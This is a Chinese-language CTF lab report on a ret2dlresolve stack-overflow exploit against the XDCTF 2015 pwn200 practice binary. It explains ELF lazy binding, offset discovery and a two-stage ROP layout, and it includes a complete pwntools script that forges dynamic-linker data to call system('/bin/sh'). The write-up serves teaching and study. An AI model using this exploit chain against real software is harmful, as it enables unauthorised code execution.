# 高级 ROP 实验报告：ret2dlresolve

## 摘要

本实验研究一种不依赖二进制文件中 `system()` 符号和 `"/bin/sh"` 字符串的控制流劫持方法。程序存在栈溢出，但 NX 阻止直接执行栈上的机器码。实验使用 ret2dlresolve：先通过 ROP 调用 `read`，把伪造的动态链接数据写入可读写内存，再把控制流交给 PLT 的动态解析入口，让运行时链接器依据伪造的符号和重定位信息解析 `system`，最后使用字符串 `"/bin/sh"` 启动 shell。

实验样本来自 CTF Wiki 的 XDCTF 2015 pwn200 32 位 Partial RELRO 练习。样本哈希、上游提交及路径记录在 `SOURCE.txt`。本机使用 WSL Ubuntu、32 位兼容运行库、GDB 与 pwntools 4.15.1。脚本在本地运行后输出 `RET2DLRESOLVE_OK`；shell 退出后进程因返回到占位地址而 SIGSEGV。

## 研究问题与利用条件

常规 ret2libc 需要知道 `system()` 的实际地址，并且需要能找到 `"/bin/sh"` 字符串。ASLR 会随机化共享库基址；如果目标程序没有导入 `system`，也没有该命令字符串，直接拼接函数地址和参数就无法完成调用。ret2dlresolve 处理的是另一个切入点：动态链接器在延迟绑定时本来就负责根据重定位记录查找函数名并解析函数地址。攻击链可以让链接器处理一份精心构造的数据，从而请求解析未由程序直接导入的符号。

这个方法依赖 ELF 动态链接结构和程序运行状态。样本启用了 Partial RELRO，保留了运行时重定位所需的 PLT/GOT 状态；程序没有 Canary 和 PIE，便于稳定定位主程序代码及 gadget；NX 开启，因此不能把溢出输入当成代码执行；`read` 已经导入程序，可在第一阶段把后续数据写进 `.bss`。样本自身没有 `system` 符号，也没有 `"/bin/sh"` 字符串。目标因此不是覆盖 GOT 中已存在的函数地址，而是伪造动态解析器读取的符号和重定位数据。

## ELF 动态解析的相关结构

程序调用外部函数时，调用点通常进入 PLT 中的桩代码。首次解析时，PLT 会转入 PLT0，再进入运行时链接器。链接器读取对应的重定位项，取得动态符号表中的符号索引，再从动态字符串表取得函数名，查找已加载共享对象中的符号并修补 GOT。后续调用可以直接跳到已经解析好的函数地址。

32 位 ELF 中，动态符号表项 `Elf32_Sym` 长 16 字节，重定位项 `Elf32_Rel` 长 8 字节。动态解析入口接收一个重定位索引，借此定位重定位表项；重定位表项又指向符号表项；符号表项中的 `st_name` 字段给出动态字符串表中的函数名偏移。若这几处关系被构造为互相一致的合法地址，链接器就会按普通延迟绑定流程解析符号。伪造的符号项和重定位项无需位于 ELF 文件原始表格内，只要它们位于进程可读的映射中，且按该 ELF 的地址和对齐规则计算出来即可。

`system` 被解析后，解析器还会把控制流交给目标函数。ret2dlresolve 的工具会安排函数参数地址，使 `system` 收到伪造数据中的 `"/bin/sh"`。本次实验没有依靠 `system@plt`，而是通过 PLT0 触发动态解析；这也是它与前面 ret2libc 题目的主要区别。

![ret2dlresolve 动态符号和重定位字段之间的引用关系](../../docs/images/ret2dlresolve-03-dynamic-linker-map.png)

## 样本检查与漏洞定位

`file` 将样本识别为 i386 32 位 ELF，动态链接，入口使用 `/lib/ld-linux.so.2`。`pwn checksec` 的结果为 Partial RELRO、无 Canary、NX 开启、No PIE。`strings` 未在样本中找到 `"/bin/sh"`。这些结果与 CTF Wiki 将该样本用作 32 位 Partial RELRO ret2dlresolve 示例的环境相符。

反汇编显示 `vuln` 在栈帧中预留约 100 字节缓冲区，然后调用 `read(0, buf, 0x100)`。读取长度 256 字节，超过局部缓冲区容量。函数尾部执行 `leave; ret`，因此输入可以覆盖保存的返回地址。GDB 在 `ret` 指令前使用 200 字节 cyclic 模式串运行程序，看到栈顶覆盖值 `0x62616164`；pwntools 的 `cyclic_find(0x62616164)` 返回 112。脚本将 `offset=112` 用于首阶段 payload。

样本中 `read@plt` 位于 `0x08048390`，PLT0 位于 `0x08048370`。pwntools 搜索到的栈清理 gadget 位于 `0x0804836a`，指令为 `add esp, 8; pop ebx; ret`。主程序未启用 PIE，所以这些主程序地址在本机运行中保持固定。脚本没有硬编码伪造数据地址，而是由 pwntools 的 `Ret2dlresolvePayload` 根据 ELF 的表位置和对齐要求生成 `data_addr` 与重定位索引。

## 两阶段输入设计

本题的 `read` 首次读取最多 256 字节。利用脚本把第一阶段 ROP 链放在偏移 112 的位置，并把整个第一阶段补齐到 256 字节。被覆盖的返回地址让程序先进入 `read@plt`，读取标准输入中的第二阶段数据到 pwntools 选定的可写地址。ROP 链还要正确设置 `read` 的三个参数：文件描述符 0、目标地址和精确长度。本实验明确传入 `len(dlresolve.payload)`，避免依赖寄存器中的残留值。

pwntools 在本机生成的 `dlresolve.data_addr` 为 `0x0804ae00`，第二阶段数据长度为 44 字节。`rop.dump()` 显示第一阶段中的 `read(0, 0x0804ae00, 44)`，随后是栈清理 gadget，再转到 PLT0。动态解析使用的重定位索引为 `0x2af8`。生成的命令字符串 `"/bin/sh"` 位于 `0x0804ae24`，相对数据区起点偏移 `0x24`。

```text
stage 1: 112 字节填充 | ROP.read(0, 0x0804ae00, 44) | PLT0 | 重定位索引
stage 2: 44 字节动态链接数据，包含伪造符号/重定位信息和 "system"、"/bin/sh"
```

实际发送时，脚本将两阶段内容拼成一次输入：前 256 字节满足漏洞函数中的原始 `read`，后续 44 字节留给 ROP 再调用的 `read`。这种分段由程序的两次系统调用边界决定。若首个 `read` 只取走部分数据，或者第二个 `read` 收到的数据长度与伪造结构长度不匹配，链接器可能读取到不完整数据并在解析时崩溃。因此脚本按样本的本地管道行为发送完整 payload，并把读入长度明确绑定到第二阶段长度。

![ret2dlresolve 两阶段输入布局和 ROP 控制流](../../docs/images/ret2dlresolve-02-two-stage-flow.png)

## pwntools 脚本

脚本先加载 ELF 并构造 `Ret2dlresolvePayload`，再通过 ROP 对象建立两次调用。`rop.read` 负责写入伪造解析数据；`rop.ret2dlresolve` 负责交给动态解析器，并把目标符号参数设置为字符串地址。最后用 `flat` 将 ROP 链放到偏移 112，并把第二阶段放到偏移 256。

```python
dlresolve = Ret2dlresolvePayload(elf, symbol="system", args=["/bin/sh"])
rop = ROP(elf)
rop.read(0, dlresolve.data_addr, len(dlresolve.payload))
rop.ret2dlresolve(dlresolve)
chain = rop.chain()
payload = flat({112: chain, 256: dlresolve.payload})
```

相较于手工填写 `Elf32_Sym`、`Elf32_Rel` 字段，pwntools 会按目标 ELF 中的动态表地址计算符号索引、字符串偏移、重定位偏移与对齐。它减少了算错表间距离的机会，但不能代替理解链的实际含义。本次用 `rop.dump()` 检查生成的参数和目标地址，也单独比较了 chain 长度与第一阶段可用空间，确认 36 字节 ROP 链可以放在偏移 112 至 256 之间。

## 运行结果与解释

脚本启动本地靶场并等待 `Welcome to XDCTF2015~!`，发送第一阶段和解析数据。动态链接器解析出 `system` 并执行 `/bin/sh` 后，脚本在 shell 中执行 `echo RET2DLRESOLVE_OK`。终端输出包含 `RET2DLRESOLVE_OK`，说明控制流已经经过伪造解析数据进入目标函数。

发送 `exit` 后，shell 结束，`system` 返回到 ret2dlresolve 链中的占位返回地址 `haaa`，因此 pwntools 显示进程以 SIGSEGV 结束。这个信号发生在成功输出标记之后，是当前链没有安排安全后续控制流的结果；它不否定动态解析和 shell 命令已经成功执行。后续若需要正常退出，可以继续设计链尾返回到有效退出路径，但课程验证目标是证明伪造符号解析和函数调用成功。

![ret2dlresolve 本地运行成功，输出 RET2DLRESOLVE_OK](../../docs/images/ret2dlresolve-01-success.png)

## 失败条件和适用范围

ret2dlresolve 不会自动绕过所有保护。样本依赖未启用 PIE 的固定主程序地址、可用的 `read` 入口、可读写的目标内存，以及 Partial RELRO 下仍可用的动态解析机制。Full RELRO 在程序启动时完成重定位并改变相关 GOT/PLT 状态，CTF Wiki 将其作为单独的变体讨论，不能把当前 Partial RELRO 脚本直接用于 Full RELRO。不同架构的 ELF 符号结构、重定位类型、PLT 调用约定及参数传递规则也不同；64 位例子需要重新计算结构布局和调用寄存器，不能照搬 32 位 payload。

运行时动态链接器版本同样会影响伪造结构能否被接受。即使地址、索引和对齐计算正确，目标 libc/ld.so 对重定位类型、符号版本和解析状态的要求仍可能不同。本文记录的是课程样本在本机 WSL 当前运行时下的实测结果，并非对所有 Linux 发行版的通用利用脚本。

## 结论

本实验从“已知函数地址和参数”推进到“控制动态链接器如何解析一个新符号”。第一阶段利用栈溢出调用 `read`，把伪造动态数据写入 `.bss`；第二阶段通过 PLT0 和构造好的重定位索引请求解析 `system`，随后将 `"/bin/sh"` 作为参数传入。GDB 确认 112 字节覆盖偏移，pwntools dump 给出 `data_addr=0x0804ae00`、重定位索引 `0x2af8`、数据长度 44 字节，本地输出 `RET2DLRESOLVE_OK` 验证整条链成功。

这道题展示了动态链接器本身也是程序执行过程的一部分。利用者无需在二进制中找到目标函数的静态入口，可以在符合重定位条件时请求运行时解析符号；但能否成功取决于 ELF 结构、RELRO、地址布局和运行时链接器实现。上述约束也是把该方法从练习样本推广到其他二进制前必须重新核对的内容。

## 与前序 ROP 方法的关系

本课程前序题目逐步改变了控制流转移后可复用的资源。ret2text 直接返回到程序已有的 `secure` 代码，函数地址和命令字符串都已存在；ret2shellcode 将输入字节作为机器码执行，因而要求目标内存可执行；ret2syscall 直接构造寄存器并触发系统调用，不依赖 libc 的 `system`；ret2libc 则复用共享库中的函数，但通常需要先获得运行时地址并找到参数字符串。它们分别把已有代码、输入代码、内核接口和共享库函数作为目标。

ret2dlresolve 又向前推进一步：攻击者没有直接给出 `system` 的运行时地址，而是控制程序调用动态链接器的延迟解析入口，并提供它所需的符号与重定位关系。解析器按自身规则计算函数地址，再按调用约定接收参数。这个机制减少了对已知 libc 基址的依赖，却引入了对 ELF 动态表、重定位类型、PLT 状态和链接器实现的依赖。它不是更通用的“万能 ROP”，而是在满足动态解析条件时的一种替代调用路径。

从实验观察来看，五类方法的差异可以概括为：ret2text 需要程序内目标函数；ret2shellcode 需要可执行输入区；ret2syscall 需要可用系统调用指令和正确寄存器；ret2libc 需要函数地址及参数；ret2dlresolve 需要可用的动态解析入口、可写区域和一致的伪造表项。所有方法仍共同依赖可控的返回地址和能容纳链条的输入空间。防护措施影响的是这些前提是否成立，不能仅凭某一个 `checksec` 标记判断整个利用链必然成功或失败。

## 复现步骤与观测检查点

在 WSL 的项目目录中激活课程虚拟环境后，进入样本目录并运行脚本。实验记录保留了来源、哈希和运行环境；脚本使用本地文件，不连接远端服务。复现时应先核对当前工作目录和文件名，避免在项目根目录误用 `./main_partial_relro_32`：

```text
cd "/mnt/d/Projects/ROP exploitation based on stack overflow/challenges/advanced-ret2dlresolve"
source ~/.venvs/rop2a/bin/activate
python3 exploit.py
```

程序先打印题目欢迎行。脚本等到该行后发送第一阶段溢出数据以及第二阶段动态解析数据；成功时，本地 shell 执行的标记命令会输出 `RET2DLRESOLVE_OK`。排查失败时，可按以下顺序核对：样本哈希和架构是否一致；偏移 112 是否来自当前二进制；`read@plt` 与 PLT0 地址是否与当前 ELF 匹配；`rop.dump()` 中 `read` 的文件描述符、数据地址和长度是否正确；第二阶段是否完整到达；动态链接器是否接受生成的符号与重定位表项。地址和布局属于当前样本的实测值，不应在更换文件后直接复用。

本次的关键证据来自不同层次：`file` 和 `checksec` 确认样本属性，GDB 的 cyclic 覆盖值定位返回地址偏移，反汇编确认漏洞函数调用 `read` 的长度，pwntools 的 ROP dump 展示第一阶段调用参数，脚本输出标记验证目标函数确实被解析并执行。报告将静态属性、动态观测和最终行为分别记录，避免只凭一次崩溃或单条输出推断整条链。

## 完整利用脚本

以下脚本是本实验目录中的实际版本。`Ret2dlresolvePayload` 负责生成伪造的解析数据；ROP 链先调用 `read` 将其写到可写内存，再调用动态解析入口。首阶段的总长度按漏洞函数最多读取 256 字节进行组织，第二阶段从偏移 256 开始：

```python
from pwn import *

context.binary = elf = ELF("./main_partial_relro_32", checksec=False)

offset = 112
dlresolve = Ret2dlresolvePayload(elf, symbol="system", args=["/bin/sh"])
rop = ROP(elf)
rop.read(0, dlresolve.data_addr, len(dlresolve.payload))
rop.ret2dlresolve(dlresolve)
chain = rop.chain()

stage1_size = 256
if len(chain) > stage1_size - offset:
    raise ValueError(f"ROP chain ({len(chain)} bytes) does not fit stage one")

payload = flat({offset: chain, stage1_size: dlresolve.payload})
io = process(elf.path)
io.recvuntil(b"Welcome to XDCTF2015~!\n")
io.send(payload)
io.sendline(b"echo RET2DLRESOLVE_OK")
io.sendline(b"exit")

result = io.recvall(timeout=3)
print(result.decode("utf-8", errors="replace"))
```

脚本会把结果写到标准输出，适合在本机终端留存运行记录。退出 shell 后出现的 SIGSEGV 对应当前链的占位返回地址，发生在成功标记输出之后；如果需要将退出状态也纳入后续验证，应为解析出的函数安排有效返回路径，并单独记录修改后的链尾行为。

## 参考资料

- CTF Wiki，《ret2dlresolve》，https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/advanced-rop/ret2dlresolve/ 。本文样本对应其 32 位 Partial RELRO pwntools 示例。
- CTF Wiki `ctf-challenges`，上游提交 `18d67d158d0729fca20597723c763f475f7968cd`，题目文件路径见 `SOURCE.txt`。

